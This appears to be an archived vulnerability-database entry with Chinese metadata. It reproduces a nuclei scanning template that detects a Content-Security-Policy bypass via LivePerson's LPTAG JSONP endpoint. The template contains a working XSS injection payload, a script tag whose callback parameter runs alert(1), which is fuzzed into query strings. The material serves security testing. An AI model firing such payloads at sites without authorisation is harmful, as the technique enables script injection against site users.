---
title: 'liveperson-lptag-csp-bypass: Content-Security-Policy Bypass - LivePerson LPTAG'
cve: ''
severity: 中危
type: ''
vendor: ''
product: LivePerson LPTAG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/liveperson-lptag-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/BUSnbbh4XUQ2d8RYDQ-01JneTjmzz5wOn5lAhV2oTVTyynu_BhQnBAGhqZQR_XzlJRGof-EW0azgd4Z0pP0F-tAd4z0aQFAV9gwigC7-V8-6cUYveiU0Fz21mgNP0kc
references:
- https://developers.liveperson.com/content-security-policy.html
- https://community.liveperson.com/kb/articles/980-content-security-policy
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://developers.liveperson.com/web-tag-overview.html
- https://community.liveperson.com/kb/articles/2044-does-your-lp-web-tag-need-to-be-updated
---

# liveperson-lptag-csp-bypass: Content-Security-Policy Bypass - LivePerson LPTAG

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BUSnbbh4XUQ2d8RYDQ-01JneTjmzz5wOn5lAhV2oTVTyynu_BhQnBAGhqZQR_XzlJRGof-EW0azgd4Z0pP0F-tAd4z0aQFAV9gwigC7-V8-6cUYveiU0Fz21mgNP0kc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：LivePerson LPTAG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: liveperson-lptag-csp-bypass

info:
  name: Content-Security-Policy Bypass - LivePerson LPTAG
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,liveperson-lptag,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "liveperson.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: liveperson_lptag_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://lptag.liveperson.net/lptag/api/account/1/configuration/applications/taglets/.jsonp?v=2.0&cb=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "liveperson_lptag_csp_xss == true"
# digest: 490a00463044022079c340ff78cd4188a280b1938ac95afd35f9ee1127076cb18aece86a2084620802204e069aae55db8d54d584800f2b77c7577c2cc651b5f8c1f75e034093c6576e05:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_liveperson-lptag-csp-bypass-content-security-policy-bypass-liveperson-lptag.yaml`](../../pocs/2025/2025_liveperson-lptag-csp-bypass-content-security-policy-bypass-liveperson-lptag.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/liveperson-lptag-csp-bypass.yaml
- https://developers.liveperson.com/content-security-policy.html
- https://community.liveperson.com/kb/articles/980-content-security-policy
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://developers.liveperson.com/web-tag-overview.html
- https://community.liveperson.com/kb/articles/2044-does-your-lp-web-tag-need-to-be-updated
